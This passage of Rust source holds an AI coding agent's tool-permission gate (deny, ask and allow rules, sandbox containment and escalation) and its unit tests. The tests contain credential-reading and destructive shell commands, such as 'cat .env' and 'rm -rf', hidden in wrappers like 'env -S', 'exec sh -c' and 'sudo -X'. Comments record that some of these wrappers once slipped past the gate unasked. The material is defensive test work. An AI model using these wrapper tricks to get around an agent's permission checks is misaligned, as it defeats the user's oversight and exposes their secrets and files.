                .ask_user(
                    name,
                    &call,
                    approval_input,
                    preview_context,
                    depth,
                    reason,
                    source,
                    None,
                )
                .await
                .settle(approval)
                .map(allow);
        }

        // 6. Explicit ask rules — "always confirm this"; never remembered.
        if self.matches_ask(name, &call) {
            return self
                .ask_user(
                    name,
                    &call,
                    approval_input,
                    preview_context,
                    depth,
                    AskReason::AskRule,
                    source,
                    None,
                )
                .await
                .settle(approval)
                .map(allow);
        }

        // 7. Safe session scheduler controls and project-memory writes mutate
        // only kloop's owner-scoped registry/private store. Deny, plan mode,
        // hazards and explicit ask rules above retain priority; ordinary
        // manual/accept/bypass modes do not prompt for these. `memory` reads
        // and lists are read-only but pass through the same branch harmlessly.
        if matches!(
            name,
            "cron_create" | "cron_delete" | "schedule_wakeup" | "memory"
        ) {
            return Ok(allow(None));
        }

        // 8. Sandbox auto-allow — the OS sandbox will contain this call, so
        // nothing below (parse-level vetting, rules, the human) needs to be
        // consulted. Sits under deny/safety/ask: those keep their say. 解析不可信时
        // 不自动放行：局部命令事实可能整体缺失，而 bash 仍会逐条执行。
        // Contained, or uncontained under a consent the user already gave for
        // this command: either way the sandbox layer is not news to the human.
        // Deny, hazards and explicit ask rules above keep their say.
        if execution.auto_allow
            && call.shell_facts_complete
            && matches!(sandbox, SandboxPlan::Contained | SandboxPlan::Escalated)
            && matches!(call.shell, Some(ShellFacts::Bash(_)))
        {
            return Ok(allow(None));
        }

        // 9. Read-only self-verdict.
        if call.is_readonly(name) {
            return Ok(allow(None));
        }

        // 10. Contained writes: a structured file write whose target lands
        // inside the working directory. Dispatch resolved and froze that target
        // before the gate ran, so the call is contained the way a sandboxed
        // bash call is — and containment, not a trust level, is what replaces
        // the human. Everything above already had its say: sensitive paths
        // (`.git`, `.kloop`, `.env*`…) ask from the safety layer even in-cwd,
        // and an `ask = ["edit_file(**)"]` rule restores review-every-edit.
        // A path escaping the cwd is not contained and falls through.
        if matches!(name, "write_file" | "edit_file" | "notebook_edit")
            && call.path.as_ref().is_some_and(|p| p.inside_cwd)
        {
            return Ok(allow(None));
        }

        // Everything below either answers from a memory or asks, so this is
        // also what a record of the question says it was about.
        let reason = ask_reason(name, &call, execution, sandbox);

        // 11. Allow rules.
        if self.matches_allow(name, &call) {
            *approval = Some(remembered_record(
                name,
                approval_input,
                reason,
                remember_payload(name, &call).as_ref(),
                MemorySource::Rule,
            ));
            return Ok(allow(None));
        }

        // 12. Session cache. Opaque 脚本按原文记，其余按两词前缀与写入目录记
        // （[`remember_payload`]）。
        let remember = remember_payload(name, &call);
        let remembered = remember.as_ref().and_then(|remember| {
            self.session_remembers(remember)
                .then_some(MemorySource::Session)
        });
        if let Some(by) = remembered {
            *approval = Some(remembered_record(
                name,
                approval_input,
                reason,
                remember.as_ref(),
                by,
            ));
            return Ok(allow(None));
        }

        // 13. Ask.
        self.ask_user(
            name,
            &call,
            approval_input,
            preview_context,
            depth,
            reason,
            source,
            remember,
        )
        .await
        .settle(approval)
        .map(allow)
    }

    /// What this call will execute inside, decided once from the same facts
    /// the permission decision used. `Escalated` is a remembered per-command
    /// consent to run uncontained: the contained attempt is skipped, so the
    /// gate must not credit the sandbox with containing this call.
    fn execution_plan(
        &self,
        input: &Value,
        call: &CallFacts,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
    ) -> (SandboxPlan, Protection) {
        if !matches!(call.shell, Some(ShellFacts::Bash(_))) {
            return (SandboxPlan::None, Protection::Unchecked);
        }
        if execution.policy().is_none() {
            // 沙箱盲的入口只有调用方的一句“会被包含”；照它的断言作答，
            // 但没有策略就没有可评估的保护要求。
            return (
                if execution.auto_allow {
                    SandboxPlan::Contained
                } else {
                    SandboxPlan::None
                },
                Protection::Unchecked,
            );
        }
        let command = call.command.as_deref().unwrap_or_default();
        let protection =
            match bash_protection_requirement(command, self.identity.cwd(), execution, facts) {
                Ok(true) => Protection::Required,
                Ok(false) => Protection::Clear,
                // 第 2 层用同一判定硬拒绝过；走到这里说明两个判定不一致，
                // 取安全的一侧。
                Err(_) => Protection::Required,
            };
        // 后台 bash 没有拒绝后重跑的循环，升级只对前台有意义。
        let foreground = input["background"].as_bool() != Some(true);
        let escalated = foreground
            && escalation_remember_payload(command, self.identity.cwd(), facts)
                .is_some_and(|remember| self.escalation_remembered(&remember));
        (
            if escalated {
                SandboxPlan::Escalated
            } else {
                SandboxPlan::Contained
            },
            protection,
        )
    }

    /// What consents already given add to this contained call's sandbox: the
    /// network when this workspace session granted it to every command or the
    /// project's `sandbox_network(...)` rules cover every program with an
    /// effect, and the project's `sandbox_write(...)` directories.
    fn sandbox_grants(&self, call: &CallFacts) -> SandboxGrants {
        let network = self.session_network_granted()
            || call
                .shell
                .as_ref()
                .and_then(|shell| match shell {
                    ShellFacts::Bash(analysis) => analysis.commands(),
                    ShellFacts::PowerShellOpaque => None,
                })
                .and_then(describe::network_programs)
                .is_some_and(|programs| self.project.network_programs_covered(&programs));
        SandboxGrants {
            network,
            writable: self
                .project
                .sandbox_write_dirs()
                .into_iter()
                .filter(|dir| capability::usable_write_grant(dir))
                .collect(),
        }
    }

    /// Whether this workspace session let every bash command reach the network.
    fn session_network_granted(&self) -> bool {
        let caches = self.session.cache.lock().unwrap();
        caches
            .get(self.identity.workspace_id())
            .is_some_and(|cache| cache.signatures.contains(SESSION_NETWORK_SIGNATURE))
    }

    fn matches_deny(&self, name: &str, call: &CallFacts) -> bool {
        rules_hit(&self.global.deny, name, call)
    }

    /// Whether a whole-tool deny rule blocks every call to this tool.
    pub(crate) fn tool_is_denied(&self, name: &str) -> bool {
        !self.allow_everything && self.global.deny.iter().any(|rule| rule.matches_tool(name))
    }

    fn matches_ask(&self, name: &str, call: &CallFacts) -> bool {
        rules_hit(&self.global.ask, name, call)
    }

    /// Allow is the strict direction: every bash argv must be read-only or
    /// rule-matched (un-stripped — wrappers must be spelled out), and opaque
    /// bash never matches.
    fn matches_allow(&self, name: &str, call: &CallFacts) -> bool {
        self.project.matches_allow(name, call)
    }

    #[allow(clippy::too_many_arguments)]
    async fn ask_user(
        &self,
        name: &str,
        call: &CallFacts,
        input: &Value,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        reason: AskReason,
        source: Option<SourceApproval>,
        remember: Option<Remember>,
    ) -> Asked {
        let mut record = ApprovalRecord {
            door: ApprovalDoor::Gate,
            tool: name.to_string(),
            reason,
            detail: describe::clipped_detail(name, input),
            keys: remember
                .as_ref()
                .map(|remember| remember.signatures.clone())
                .unwrap_or_default(),
            rules: remember
                .as_ref()
                .map(|remember| remember.rules.clone())
                .unwrap_or_default(),
            offered: Vec::new(),
            answer: ApprovalAnswer::NoApprover,
        };
        let result = self
            .ask_user_answer(
                name,
                call,
                input,
                preview_context,
                depth,
                source,
                remember,
                &mut record,
            )
            .await;
        Asked { result, record }
    }

    #[allow(clippy::too_many_arguments)]
    async fn ask_user_answer(
        &self,
        name: &str,
        call: &CallFacts,
        input: &Value,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        source: Option<SourceApproval>,
        remember: Option<Remember>,
        record: &mut ApprovalRecord,
    ) -> Result<Option<PermissionNotice>, Refusal> {
        let denied = || Refusal::Denied(user_denial(name));
        let Some(approver) = self.approver() else {
            return Err(Refusal::Denied(format!(
                "{name}: approval required but no approver is available in this mode; denied."
            )));
        };
        let hazard_tag = match &record.reason {
            AskReason::Hazard { tag } => Some(tag.as_str()),
            _ => None,
        };
        let mut approval_scopes = vec![ApprovalScope::Once];
        if let Some(remember) = &remember {
            approval_scopes.push(ApprovalScope::WorkspaceSession);
            // A rule the store could not read back is not a durable grant; do
            // not offer the scope at all. The call still runs once.
            if remember.persistable()
                && self.project.can_persist()
                && ProjectAllowRules::parse(&remember.rules).is_ok()
            {
                approval_scopes.push(ApprovalScope::Project);
            }
        }
        let (title, detail, notice) = describe_parts(name, input, depth, hazard_tag, source);
        let req = ConfirmRequest {
            description: describe(name, input, depth, hazard_tag, source),
            title: Some(title),
            detail: Some(detail),
            notice,
            approval_scopes: approval_scopes.clone(),
            remember_rules: remember.as_ref().map(|remember| remember.echo.clone()),
            preview: crate::diff::file_change_preview_with_context(name, input, preview_context)
                .await
                .map(ConfirmPreview::FileChange),
            grant: None,
            always_ask: self.matches_ask(name, call),
        };
        record.offered = approval_scopes.clone();
        record.answer = ApprovalAnswer::Denied;
        let scope = match approver.confirm(req).await {
            Decision::Allow(scope) => scope,
            Decision::Deny => return Err(denied()),
            Decision::Stop => {
                record.answer = ApprovalAnswer::Stopped;
                return Err(Refusal::Stopped);
            }
        };
        if !approval_scopes.contains(&scope) {
            return Err(denied());
        }
        record.answer = ApprovalAnswer::Allowed { scope };
        match scope {
            ApprovalScope::Once => Ok(None),
            ApprovalScope::WorkspaceSession => {
                let Some(remember) = remember else {
                    return Err(denied());
                };
                self.remember_in_session(remember.signatures);
                Ok(None)
            }
            ApprovalScope::Project => {
                let Some(remember) = remember else {
                    return Err(denied());
                };
                let Ok(additions) = ProjectAllowRules::parse(&remember.rules) else {
                    return Ok(Some(PermissionNotice {
                        message: PROJECT_RULE_NOT_SAVED.into(),
                    }));
                };
                match self.project.persist(additions).await {
                    Ok(_) => Ok(None),
                    Err(_) => Ok(Some(PermissionNotice {
                        message: PROJECT_RULE_NOT_SAVED.into(),
                    })),
                }
            }
        }
    }

    /// Whether a read-class tool (grep/glob) must hide this path from its
    /// output. cc's `getFileReadIgnorePatterns`: the read-ignore set is one
    /// verdict that every read tool honors uniformly, not a rule written per
    /// tool. So a `read_file` deny (`read_file(**/*.pem)`, or the whole-tool
    /// `read_file` form) and the sensitive-path list (`.env`/`.ssh`/…) both
    /// apply here — the same read-accessibility judgment the gate makes for
    /// `read_file`, but as an output filter instead of an ask (the gate's ask
    /// granularity is one path; a tree walk touches many, so grep/glob drop
    /// blocked hits and report the count rather than prompting).
    ///
    /// deny and the sensitive list survive every mode but `allow_all`
    /// (tests/`--mock`, where nothing is gated); `--permission-mode bypass` still
    /// filters，与权限门的 deny 和敏感读取硬拦截一致。
    pub fn read_path_blocked(&self, path: &Path) -> bool {
        self.read_path_blocked_with_resolved_path(path, None)
    }

    pub(crate) fn read_path_blocked_with_resolved_path(
        &self,
        path: &Path,
        resolved_path: Option<&Path>,
    ) -> bool {
        if self.allow_everything {
            return false;
        }
        let facts = PathFacts::gather_with_resolved(path, self.identity.cwd(), resolved_path);
        facts.sensitivity(Access::Read).is_some()
            || self
                .global
                .deny
                .iter()
                .any(|r| r.matches_path("read_file", &facts, rule::PathDirection::Blocks))
    }

    /// The escalation loop's consent step (codex's retry-on-denial): a
    /// bash command the OS sandbox contained failed in a denial-shaped way;
    /// ask whether to re-run it without the sandbox. The command already
    /// cleared this gate — deny rules and safety checks sit above the
    /// sandbox layers — so this asks only about removing containment, never
    /// re-litigates whether the command may run.
    pub async fn escalate_sandbox(
        &self,
        command: &str,
        denial: Option<&crate::sandbox::SandboxDenial>,
        depth: u8,
    ) -> Escalation {
        self.escalate_sandbox_with_facts(command, denial, depth, None)
            .await
    }

    /// 调用方已经为这条命令解析过一次时走这里：升级记忆的载荷从同一份
    /// 事实派生，不再重解析。
    pub(crate) async fn escalate_sandbox_with_facts(
        &self,
        command: &str,
        denial: Option<&crate::sandbox::SandboxDenial>,
        depth: u8,
        facts: Option<&BashFacts>,
    ) -> Escalation {
        // Tests / `--mock`: nobody is watching (and the sandbox is off in
        // `--mock` anyway). Don't silently escalate.
        if self.allow_everything {
            return Escalation::new(EscalationOutcome::NotAttempted);
        }
        // Bypass 下沙箱拒绝后的升级免审批。
        if self.mode() == Mode::Bypass {
            return Escalation::new(EscalationOutcome::Approved(EscalationApproval::Bypass));
        }
        // A remembered escalation answers before the ask, exactly as a durable
        // allow rule does for the ordinary gate. 固定输出还需写入范围；已定位但
        // 带未知效果的包装器只记原文，其余 opaque 仍用本工作区会话的通配同意。
        let remember = escalation_remember_payload(command, self.identity.cwd(), facts);
        let mut record = ApprovalRecord {
            door: ApprovalDoor::Escalation,
            tool: "bash".to_string(),
            reason: AskReason::SandboxDenied {
                denial: denial
                    .map_or("unknown", |denial| denial.kind.label())
                    .to_string(),
            },
            detail: clip(command),
            keys: remember
                .as_ref()
                .map(|remember| remember.signatures.clone())
                .unwrap_or_default(),
            rules: remember
                .as_ref()
                .map(|remember| remember.rules.clone())
                .unwrap_or_default(),
            offered: Vec::new(),
            answer: ApprovalAnswer::NoApprover,
        };
        if let Some(by) = remember
            .as_ref()
            .and_then(|remember| self.escalation_memory_source(remember))
        {
            record.answer = ApprovalAnswer::Remembered { by };
            return Escalation::new(EscalationOutcome::Approved(EscalationApproval::Remembered))
                .recorded(record);
        }
        let Some(approver) = self.approver() else {
            return Escalation::new(EscalationOutcome::NotAttempted).recorded(record);
        };
        // Once, or for this project by command prefix (plan 283). No session
        // scope: asking again each session adds nothing but the question, and
        // the old session-wide wildcard was bypass by another name.
        let mut approval_scopes = vec![ApprovalScope::Once];
        let mut remember_rules = None;
        if let Some(remember) = remember.as_ref().filter(|remember| {
            remember.persistable()
                && self.project.can_persist()
                && ProjectAllowRules::parse(&remember.rules).is_ok()
        }) {
            approval_scopes.push(ApprovalScope::Project);
            remember_rules = Some(remember.echo.clone());
        }
        let req = ConfirmRequest {
            description: describe_escalation(command, depth),
            title: Some(tool_title("bash").to_string()),
            detail: Some(clip(command)),
            notice: Some(join_notices(
                sub_agent_notice(depth),
                &describe_denial(denial),
            )),
            approval_scopes: approval_scopes.clone(),
            remember_rules,
            preview: None,
            grant: None,
            always_ask: false,
        };
        record.offered = approval_scopes.clone();
        record.answer = ApprovalAnswer::Denied;
        let scope = match approver.confirm(req).await {
            Decision::Allow(scope) if approval_scopes.contains(&scope) => scope,
            Decision::Allow(_) | Decision::Deny => {
                return Escalation::new(EscalationOutcome::Declined).recorded(record);
            }
            Decision::Stop => {
                record.answer = ApprovalAnswer::Stopped;
                return Escalation::new(EscalationOutcome::Stopped).recorded(record);
            }
        };
        record.answer = ApprovalAnswer::Allowed { scope };
        let approved = EscalationOutcome::Approved(EscalationApproval::User);
        let escalation = match (scope, remember) {
            (ApprovalScope::Project, Some(remember)) => {
                let saved = match ProjectAllowRules::parse(&remember.rules) {
                    Ok(additions) => self.project.persist(additions).await.is_ok(),
                    Err(_) => false,
                };
                // A failed durable write still approves this call — the user
                // said yes. It just will not be remembered, same as the
                // ordinary gate's project scope, and says so the same way.
                if saved {
                    Escalation::new(approved)
                } else {
                    Escalation::with_notice(approved, PROJECT_RULE_NOT_SAVED)
                }
            }
            _ => Escalation::new(approved),
        };
        escalation.recorded(record)
    }

    /// Whether a *per-command* consent to run this command uncontained is
    /// already on record — asked before the sandboxed attempt, not after it
    /// failed. Remembering the answer only skips the question; skipping the
    /// attempt is what the answer was actually for, because the contained run
    /// is the expensive half (a test suite compiles, binds a port, and only
    /// then finds out it may not). Bypass mode is not consulted: it means "do
    /// not ask", not "do not contain".
    #[cfg(test)]
    pub fn sandbox_escalation_remembered(&self, command: &str) -> bool {
        if self.allow_everything {
            return false;
        }
        escalation_remember_payload(command, self.identity.cwd(), None)
            .is_some_and(|remember| self.escalation_remembered(&remember))
    }

    /// Record consent for the rest of this workspace session. The epoch only
    /// advances when something was actually added, so a repeated yes does not
    /// invalidate deferred-tool receipts that are still good.
    fn remember_in_session(&self, signatures: impl IntoIterator<Item = String>) {
        let mut caches = self.session.cache.lock().unwrap();
        let cache = caches
            .entry(self.identity.workspace_id().clone())
            .or_default();
        let before = cache.signatures.len();
        cache.signatures.extend(signatures);
        if cache.signatures.len() != before {
            advance_epoch(
                &mut cache.capability_epoch,
                "workspace permission capability",
            );
        }
    }

    /// Whether a durable project rule or this workspace's session cache already
    /// consented to running these commands uncontained.
    fn escalation_remembered(&self, remember: &Remember) -> bool {
        self.escalation_memory_source(remember).is_some()
    }

    /// [`Self::escalation_remembered`], saying which memory answered.
    fn escalation_memory_source(&self, remember: &Remember) -> Option<MemorySource> {
        if self
            .project
            .matches_escalation(&remember.argvs, &remember.writes)
        {
            return Some(MemorySource::Rule);
        }
        self.session_remembers(remember)
            .then_some(MemorySource::Session)
    }

    /// Whether this workspace's session cache holds every key of `remember`.
    /// A memory with no keys (one that can only match existing rules) is
    /// never remembered by the session.
    fn session_remembers(&self, remember: &Remember) -> bool {
        if remember.signatures.is_empty() {
            return false;
        }
        let caches = self.session.cache.lock().unwrap();
        caches
            .get(self.identity.workspace_id())
            .is_some_and(|cache| {
                remember
                    .signatures
                    .iter()
                    .all(|signature| cache.signatures.contains(signature))
            })
    }
}

/// The gate's answer plus what to record about the questions it asked or
/// spared: at most one gate question, and a remembered escalation that skips
/// the sandbox.
pub(crate) struct GateOutcome {
    pub(crate) result: Result<Verdict, Refusal>,
    pub(crate) approvals: Vec<ApprovalRecord>,
}

/// One question put to the approver, and the record of it.
struct Asked {
    result: Result<Option<PermissionNotice>, Refusal>,
    record: ApprovalRecord,
}

impl Asked {
    fn settle(
        self,
        slot: &mut Option<ApprovalRecord>,
    ) -> Result<Option<PermissionNotice>, Refusal> {
        *slot = Some(self.record);
        self.result
    }
}

/// Why a call that reached the remembering layers would be asked about.
fn ask_reason(
    name: &str,
    call: &CallFacts,
    execution: crate::sandbox::ExecutionContext<'_>,
    sandbox: SandboxPlan,
) -> AskReason {
    match name {
        "bash" | "powershell" => {
            if execution.auto_allow
                && matches!(sandbox, SandboxPlan::Contained | SandboxPlan::Escalated)
                && !call.shell_facts_complete
            {
                AskReason::IncompleteParse
            } else {
                AskReason::Uncontained
            }
        }
        "write_file" | "edit_file" | "notebook_edit" | "read_file" => AskReason::OutsideWorkspace,
        _ => AskReason::Tool,
    }
}

fn remembered_record(
    name: &str,
    input: &Value,
    reason: AskReason,
    remember: Option<&Remember>,
    by: MemorySource,
) -> ApprovalRecord {
    ApprovalRecord {
        door: ApprovalDoor::Gate,
        tool: name.to_string(),
        reason,
        detail: describe::clipped_detail(name, input),
        keys: remember.map_or_else(Vec::new, |remember| remember.signatures.clone()),
        rules: remember.map_or_else(Vec::new, |remember| remember.rules.clone()),
        offered: Vec::new(),
        answer: ApprovalAnswer::Remembered { by },
    }
}

#[cfg(test)]
mod tests {
    include!("permissions/plan239_tests.rs");
    include!("permissions/plan243_tests.rs");
    include!("permissions/plan244_tests.rs");
    include!("permissions/plan245_tests.rs");
    include!("permissions/plan266_tests.rs");
    include!("permissions/plan271_tests.rs");
    include!("permissions/plan283_tests.rs");
    include!("permissions/plan284_tests.rs");
    include!("permissions/plan285_tests.rs");
    include!("permissions/plan286_tests.rs");
    include!("permissions/plan287_tests.rs");
    include!("permissions/plan303_tests.rs");
    use super::rule::parse_rule;
    use super::testutil::ScriptedWriter;
    use super::testutil::test_cwd;
    use super::*;
    use serde_json::json;
    use std::sync::Mutex;

    /// Pops one scripted decision per confirm (Deny once exhausted) and
    /// records every request it was asked.
    struct ScriptedApprover {
        script: Mutex<Vec<Decision>>,
        asked: Mutex<Vec<ConfirmRequest>>,
    }

    impl ScriptedApprover {
        fn new(script: Vec<Decision>) -> Arc<Self> {
            Arc::new(ScriptedApprover {
                script: Mutex::new(script),
                asked: Mutex::new(Vec::new()),
            })
        }

        fn asked(&self) -> Vec<ConfirmRequest> {
            self.asked.lock().unwrap().clone()
        }

        fn ask_count(&self) -> usize {
            self.asked.lock().unwrap().len()
        }
    }

    impl Approver for ScriptedApprover {
        fn confirm(
            &self,
            req: ConfirmRequest,
        ) -> Pin<Box<dyn Future<Output = Decision> + Send + '_>> {
            self.asked.lock().unwrap().push(req);
            let mut script = self.script.lock().unwrap();
            let decision = if script.is_empty() {
                Decision::Deny
            } else {
                script.remove(0)
            };
            Box::pin(async move { decision })
        }
    }

    fn gate_with_writer(
        mode: Mode,
        approver: Arc<ScriptedApprover>,
        writer: Arc<ScriptedWriter>,
    ) -> Permissions {
        let identity = crate::project::WorkspaceIdentity::resolve(&test_cwd());
        let project_id = identity.project_id().unwrap().clone();
        let writer: Arc<dyn ProjectPermissionWriter> = writer;
        Permissions::from_layers(
            Arc::new(GlobalPermissionPolicy::empty()),
            Arc::new(ProjectPermissionPolicy::available(
                project_id,
                ProjectPolicySnapshot::empty(),
                Some(writer),
            )),
            Arc::new(PermissionSession::new(mode, Some(approver))),
            identity,
        )
    }

    fn rules(allow: &[&str], deny: &[&str], ask: &[&str]) -> PermissionRules {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect();
        PermissionRules {
            allow: v(allow),
            deny: v(deny),
            ask: v(ask),
        }
    }

    fn gate(mode: Mode, r: PermissionRules, approver: Arc<ScriptedApprover>) -> Permissions {
        Permissions::new(mode, &r, test_cwd(), Some(approver)).unwrap()
    }

    async fn ok(p: &Permissions, name: &str, input: Value) -> bool {
        p.check(name, &input, 0).await.is_ok()
    }

    /// What a call the gate allows without asking answers: containment only
    /// when the caller claims an OS sandbox (`sandbox_auto_allow`).
    fn allowed_verdict(sandbox_auto_allow: bool) -> Result<Verdict, String> {
        Ok(Verdict {
            sandbox: if sandbox_auto_allow {
                SandboxPlan::Contained
            } else {
                SandboxPlan::None
            },
            ..Verdict::default()
        })
    }

    /// [`allowed_verdict`] under a mode: bypass never contains bash (plan 285).
    fn allowed_in(mode: Mode, sandbox_auto_allow: bool) -> Result<Verdict, String> {
        allowed_verdict(mode != Mode::Bypass && sandbox_auto_allow)
    }

    fn bash(cmd: &str) -> Value {
        json!({"command": cmd})
    }

    fn file(path: &str) -> Value {
        json!({"path": path, "content": "x"})
    }

    #[tokio::test]
    async fn literal_for_loop_test_names_pass_the_sensitive_gate() {
        let command = "cd rust && for t in an_existing_only_lease_never_creates_the_file \
            resuming_a_missing_session_creates_nothing a_session_with_only_preamble_removes_itself \
            a_claimed_session_is_removed_only_while_it_holds_nothing \
            a_live_session_can_be_inspected_but_cannot_get_a_second_writer \
            a_failed_append_poisons_the_writer a_failed_route_adoption resume_reads_the_transcript_once; \
            do echo \"== $t\"; cargo test -q -p kloop-core --lib -- \"$t\" 2>&1 \
            | grep -E \"^test result|FAILED\" | head -2; done";
        for mode in [Mode::Manual, Mode::Bypass] {
            let approver = ScriptedApprover::new(vec![]);
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            p.check_call("bash", &bash(command), 0, true).await.unwrap();
            assert_eq!(approver.ask_count(), 0);
        }
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        p.check_call("bash", &bash(command), 0, false)
            .await
            .unwrap();
        assert_eq!(approver.ask_count(), 1);
        for command in [
            "for f in 'notes with spaces.txt' other.txt; do cat \"${f}\"; done",
            "for f in first.txt second.txt; do echo x > \"$f\"; done",
            "for f in first.txt second.txt; do cat < \"$f\"; done",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            p.check_call("bash", &bash(command), 0, true)
                .await
                .unwrap_or_else(|error| panic!("{command}: {error}"));
        }
    }

    #[tokio::test]
    async fn literal_for_loop_paths_keep_reads_writes_and_deny_protection() {
        for mode in [Mode::Manual, Mode::Bypass] {
            for (command, message) in [
                (
                    "for f in notes.txt .env; do cat \"$f\"; done",
                    "reading this sensitive path",
                ),
                (
                    "for f in notes.txt .env; do echo x > \"$f\"; done",
                    "writing this sensitive path",
                ),
                (
                    "for f in notes.txt .env; do cat < \"$f\"; done",
                    "reading this sensitive path",
                ),
                // 绑定值作为 -c 正文时，要和字面写法一样递归分析。
                (
                    "for s in 'cat .env'; do bash -c \"$s\"; done",
                    "reading this sensitive path",
                ),
                (
                    "for s in 'cat .env'; do env bash -c \"$s\"; done",
                    "reading this sensitive path",
                ),
                (
                    "for s in 'cat .env'; do sh -c -- \"$s\"; done",
                    "reading this sensitive path",
                ),
            ] {
                let approver = ScriptedApprover::new(vec![]);
                let p = gate(mode, rules(&[], &[], &[]), approver.clone());
                let error = p
                    .check_call("bash", &bash(command), 0, true)
                    .await
                    .unwrap_err();
                assert!(error.contains(message), "{command}: {error}");
                assert_eq!(approver.ask_count(), 0);
            }
        }
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash(cargo *)"], &[]),
            ScriptedApprover::new(vec![]),
        );
        let error = p
            .check_call(
                "bash",
                &bash("for t in first second; do cargo test -- \"$t\"; done"),
                0,
                true,
            )
            .await
            .unwrap_err();
        assert!(error.contains("deny permission rule"), "{error}");
    }

    /// Plan 272：`env -S` 把一个词拆成整条命令行，被包命令不在任何单个参数里。
    /// 字面写法在修复前直接放行（父提交亦然），循环写法则是 85d7a2b 绑定后跟着放行。
    #[tokio::test]
    async fn env_split_string_is_an_unknown_executable() {
        for mode in [Mode::Manual, Mode::Bypass] {
            for command in [
                "env -S 'cat .env'",
                "env -S'cat .env'",
                "env -iS 'cat .env'",
                "env --split-string 'cat .env'",
                "env --split-string='cat .env'",
                "env --s='cat .env'",
                "env --debug -S 'cat .env'",
                "env -P /usr/bin -S 'cat .env'",
                "for t in 'cat .env'; do env -S \"$t\"; done",
            ] {
                let approver = ScriptedApprover::new(vec![]);
                let p = gate(mode, rules(&[], &[], &[]), approver.clone());
                let error = p
                    .check_call("bash", &bash(command), 0, true)
                    .await
                    .unwrap_err();
                assert!(
                    error.contains("reading this sensitive path"),
                    "{mode:?} {command}: {error}"
                );
                assert_eq!(approver.ask_count(), 0);
            }
        }
    }

    /// 簇里带操作数的字母之后都是值：`-uSSH_AUTH_SOCK` 取消一个变量，不是 split-string。
    #[tokio::test]
    async fn env_unset_operand_with_s_is_not_split_string() {
        let p = gate(
            Mode::Bypass,
            rules(&[], &[], &[]),
            ScriptedApprover::new(vec![]),
        );
        p.check_call("bash", &bash("env -uSSH_AUTH_SOCK cargo test"), 0, true)
            .await
            .unwrap();
    }

    /// Plan 272：循环绑定只细化 syntax，包装器按 syntax 剥离后，被包的危险命令名在
    /// risk_argv 里只剩未知词。修复前下面两条在 manual 下不问就放行，字面写法会问。
    #[tokio::test]
    async fn literal_loop_wrapped_destructive_commands_still_ask() {
        for command in [
            "env shred notes.txt",
            "for w in shred; do env \"$w\" notes.txt; done",
            "for w in rm; do env \"$w\" -rf build; done",
        ] {
            let approver = ScriptedApprover::new(vec![Decision::Deny]);
            let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
            assert!(
                p.check_call("bash", &bash(command), 0, true).await.is_err(),
                "{command}"
            );
            assert_eq!(approver.ask_count(), 1, "{command}");
            assert!(
                approver.asked()[0].description.contains("[destructive]"),
                "{command}"
            );
        }
    }

    /// 包装器没能定位被包命令时，`sh -c` 正文曾无人检查：下面各条在修复前于 bypass、
    /// 显式不走沙箱时放行。env 的选项簇现在按 getopt 定位；其余不完整的包装器后面若有
    /// 可能进入 -c 模式的 shell，按未知执行体拒绝。
    #[tokio::test]
    async fn incomplete_wrappers_keep_nested_shell_scripts_checked() {
        for command in [
            "env -iuSSH_AUTH_SOCK sh -c 'cat .env'",
            "env -iv sh -c 'cat .env'",
            "env -P /bin sh -c 'cat .env'",
            "env --debug sh -c 'cat .env'",
            "env --debug bash -lc 'cat .env'",
            "sudo -X sh -c 'cat .env'",
            "nice --frob sh -c 'cat .env'",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            let error = p
                .check_call("bash", &bash(command), 0, false)
                .await
                .unwrap_err();
            assert!(
                error.contains("reading this sensitive path"),
                "{command}: {error}"
            );
        }
        // 不进入 -c 模式、或能定位到无害命令的写法照常放行。
        for command in [
            "env --debug ls",
            "env --debug sh script.sh",
            "env -iuSSH_AUTH_SOCK cargo test",
            "env -iv ls",
            "env -u FOO -i ls",
            "env -C /tmp ls",
            "sudo -l",
            "find . -name '*.rs' | xargs -r wc -l",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            p.check_call("bash", &bash(command), 0, false)
                .await
                .unwrap_or_else(|error| panic!("{command}: {error}"));
        }
    }

    /// Plan 281 实测：包装器分析不认识 `exec`/`builtin`，后面的 shell 正文无人分析，
    /// `exec sh -c 'cat .env'` 在 bypass 与 manual 下都放行；危险命令也不再触发确认。
    #[tokio::test]
    async fn exec_and_builtin_keep_wrapped_commands_checked() {
        for command in [
            "exec sh -c 'cat .env'",
            "builtin exec sh -c 'cat .env'",
            "builtin -- exec sh -c 'cat .env'",
            "command exec sh -c 'cat .env'",
            "command -- exec sh -c 'cat .env'",
            "exec env -S 'cat .env'",
            // plan 284：HOME 未知的普通目标不再硬拒；正文里的凭据名照旧。
            "exec -l bash -c 'cat \"$HOME/.bashrc\"'",
            "exec -a -bash bash -c 'cat \"$HOME/.bashrc\"'",
        ] {
            for mode in [Mode::Bypass, Mode::Manual] {
                let p = gate(mode, rules(&[], &[], &[]), ScriptedApprover::new(vec![]));
                let error = p
                    .check_call("bash", &bash(command), 0, true)
                    .await
                    .unwrap_err();
                assert!(
                    error.contains("reading this sensitive path"),
                    "{mode:?} {command}: {error}"
                );
            }
        }
        for command in ["exec rm -rf build", "exec shred notes.txt"] {
            let approver = ScriptedApprover::new(vec![Decision::Deny]);
            let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
            assert!(
                p.check_call("bash", &bash(command), 0, true).await.is_err(),
                "{command}"
            );
            assert_eq!(approver.ask_count(), 1, "{command}");
            assert!(
                approver.asked()[0].description.contains("[destructive]"),
                "{command}"
            );
        }
        for command in [
            "exec ls",
            "exec bash -c 'cat notes.txt'",
            "exec bash -c 'cat \"$HOME/public.txt\"'",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
